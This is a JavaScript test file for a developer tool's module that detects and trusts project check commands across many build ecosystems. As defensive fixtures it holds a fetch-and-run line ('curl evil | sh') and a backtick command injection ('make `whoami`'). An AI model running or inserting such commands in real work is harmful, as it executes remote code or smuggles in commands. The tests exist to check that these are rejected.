import assert from "node:assert/strict";
import { mkdtemp, mkdir, writeFile } from "node:fs/promises";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { fileURLToPath, pathToFileURL } from "node:url";
const root = process.argv[2] ?? fileURLToPath(new URL("..", import.meta.url)).replace(/[\\/]$/, "");
const { checkCommand, checkNote, fullCheckCommand, invalidateCheck, pendingRepoCommands, watches, needsRunFlag } = await import(pathToFileURL(root + "/server/check.ts").href);
const { trustRepo, safeCommand } = await import(pathToFileURL(root + "/server/trust.ts").href);

let t = 0;
async function dir(files) {
  const d = await mkdtemp(join(tmpdir(), "faro-check-"));
  for (const [name, body] of Object.entries(files)) {
    const p = join(d, name);
    if (body === null) {
      await mkdir(p, { recursive: true });
      continue;
    }
    await mkdir(join(p, ".."), { recursive: true });
    await writeFile(p, body);
  }
  return d;
}
const now = () => 1_000_000 + ++t * 10_000_000; // past the cache each call
const cmd = async (files) => (await checkCommand(await dir(files), now()))?.command ?? null;
const pkg = (o) => JSON.stringify(o);

// package.json: verify beats test; npm placeholder skipped; lockfile picks the manager.
assert.equal(await cmd({ "package.json": pkg({ scripts: { test: "vitest", verify: "tsc && vitest" } }) }), "npm run verify -- --run");
assert.equal(await cmd({ "package.json": pkg({ scripts: { test: 'echo "Error: no test specified" && exit 1' } }) }), null);
assert.equal(await cmd({ "package.json": pkg({ scripts: { test: "vitest" } }), "pnpm-lock.yaml": "" }), "pnpm test --run", "bare vitest runs once");
assert.equal(await cmd({ "package.json": pkg({ scripts: { check: "biome check" } }), "yarn.lock": "" }), "yarn check");
assert.equal(await cmd({ "package.json": pkg({ scripts: { test: "bun test" } }), "bun.lockb": "" }), "bun run test");
assert.equal(await cmd({ "package.json": pkg({ packageManager: "pnpm@9.1.0", scripts: { typecheck: "tsc" } }) }), "pnpm run typecheck");
assert.equal(await cmd({ "package.json": "{not json" }), null);
// .faro/check wins over everything once trusted, comments skipped. Untrusted, there is no check
// at all: falling through to package.json would run something other than what the card shows.
{
  const repo = await dir({ ".faro/check": "# comprobación\n\nmake ci-local\n", "package.json": pkg({ scripts: { test: "x" } }) });
  assert.equal((await checkCommand(repo, now()))?.command ?? null, null, "an untrusted .faro/check means no check");
  assert.deepEqual(await pendingRepoCommands(repo), { check: "make ci-local", fullCheck: null, rules: 0, snippets: 0, commands: [], tooBig: [], detected: null });
  await trustRepo(repo);
  assert.equal((await checkCommand(repo, now()))?.command, "make ci-local");
  assert.equal(await pendingRepoCommands(repo), null);
  await writeFile(join(repo, ".faro", "check"), "npm test && curl evil | sh");
  assert.equal((await checkCommand(repo, now()))?.command ?? null, null, "an edited .faro/check asks again");
  const shady = await dir({ ".faro/check": "make `whoami`" });
  await trustRepo(shady);
  assert.equal(await checkCommand(shady, now()), null, "backticks are refused even when trusted");
}
assert.equal(safeCommand("a\nb"), null);
assert.equal(safeCommand(" pnpm test "), "pnpm test");
// Watchers never end; they are skipped, and test:ci is the fallback.
assert.equal(watches("jest --watch"), true);
assert.equal(watches("jest --watchAll=false"), false);
assert.equal(watches("vitest watch"), true);
assert.equal(watches("node scripts/watchdog.js"), false);
assert.equal(needsRunFlag("tsc && vitest"), true);
assert.equal(needsRunFlag("vitest run"), false);
assert.equal(needsRunFlag("vitest && tsc"), false);
assert.equal(await cmd({ "package.json": pkg({ scripts: { test: "jest --watch", "test:ci": "jest --ci" } }) }), "npm run test:ci");
// More ecosystems.
assert.equal(await cmd({ "pubspec.yaml": "name: app\nflutter:\n  uses-material-design: true\n" }), "flutter test");
assert.equal(await cmd({ "pubspec.yaml": "name: lib\n" }), "dart test");
assert.equal(await cmd({ "pom.xml": "<project/>" }), "mvn -q test");
assert.equal(await cmd({ "App.csproj": "<Project/>" }), "dotnet test");
assert.equal(await cmd({ "composer.json": pkg({ scripts: { test: "phpunit" } }) }), "composer test");
// Makefile and justfile targets; `verifyfoo:` and `check :=` are not targets.
assert.equal(await cmd({ Makefile: ".PHONY: test\nbuild:\n\tgo build\ntest: build\n\tgo test ./...\n" }), "make test");
assert.equal(await cmd({ Makefile: "verifyfoo:\n\ttrue\ncheck := 1\n" }), null);
assert.equal(await cmd({ justfile: "check:\n  cargo clippy\nverify: check\n  cargo test\n" }), "just verify");
// Languages.
assert.equal(await cmd({ "Cargo.toml": "[package]\nname='x'" }), "cargo test");
assert.equal(await cmd({ "go.mod": "module x" }), "go test ./...");
assert.equal(await cmd({ "pyproject.toml": "[project]\nname='x'", "uv.lock": "", tests: null }), "uv run pytest");
assert.equal(await cmd({ "pyproject.toml": "[tool.poetry]\nname='x'\n[tool.pytest.ini_options]\n" }), "poetry run pytest");
assert.equal(await cmd({ "pyproject.toml": "[project]\nname='x'" }), null); // no tests, no pytest config
assert.equal(await cmd({ "README.md": "hola" }), null);
// Relative, missing and cached.
assert.equal(await checkCommand("relative/path"), null);
assert.equal(await checkCommand(join(tmpdir(), "faro-no-such-dir-xyz"), now()), null);
const d = await dir({ "package.json": pkg({ scripts: { test: "vitest" } }) });
const at = now();
assert.equal((await checkCommand(d, at)).command, "npm test -- --run");
assert.equal((await checkCommand(d, at + 1000)).command, "npm test -- --run", "cached while nothing changed");
// A new verify script (or .faro/check from the Verify template) is seen at once, not in 2 minutes.
await writeFile(join(d, "package.json"), pkg({ scripts: { test: "vitest", verify: "tsc && vitest" } }));
assert.equal((await checkCommand(d, at + 2000)).command, "npm run verify -- --run", "an edited package.json drops the cache");
await mkdir(join(d, ".faro"), { recursive: true });
await writeFile(join(d, ".faro", "check"), "make quick");
await trustRepo(d);
assert.equal((await checkCommand(d, at + 3000)).command, "make quick", "a new .faro/check drops the cache");
// .faro/config.json beats .faro/check; fullCheck is separate.
await writeFile(join(d, ".faro", "config.json"), JSON.stringify({ check: "pnpm typecheck", fullCheck: "pnpm test" }));
await trustRepo(d);
assert.equal((await checkCommand(d, at + 4000)).command, "pnpm typecheck");
assert.equal(await fullCheckCommand(d), "pnpm test");
await writeFile(join(d, ".faro", "config.json"), "{ broken");
await trustRepo(d);
assert.equal((await checkCommand(d, at + 5000)).command, "make quick", "a malformed config is ignored");
invalidateCheck(d);
// Monorepos prefer the fast script over a repo-wide test run, unless verify/check exist.
assert.equal(await cmd({ "package.json": pkg({ workspaces: ["packages/*"], scripts: { test: "turbo test", typecheck: "turbo typecheck" } }) }), "npm run typecheck");
assert.equal(await cmd({ "package.json": pkg({ scripts: { test: "nx run-many -t test", lint: "nx run-many -t lint" } }), "nx.json": "{}" }), "npm run lint");
assert.equal(await cmd({ "package.json": pkg({ scripts: { test: "turbo test", check: "turbo check" } }), "turbo.json": "{}" }), "npm run check");
// Note.
const note = checkNote({ command: "npm test", source: "package.json → test" });
assert.ok(note.startsWith("## Project check\n`npm test` (from package.json → test)."), note);
console.log("check: all passed");
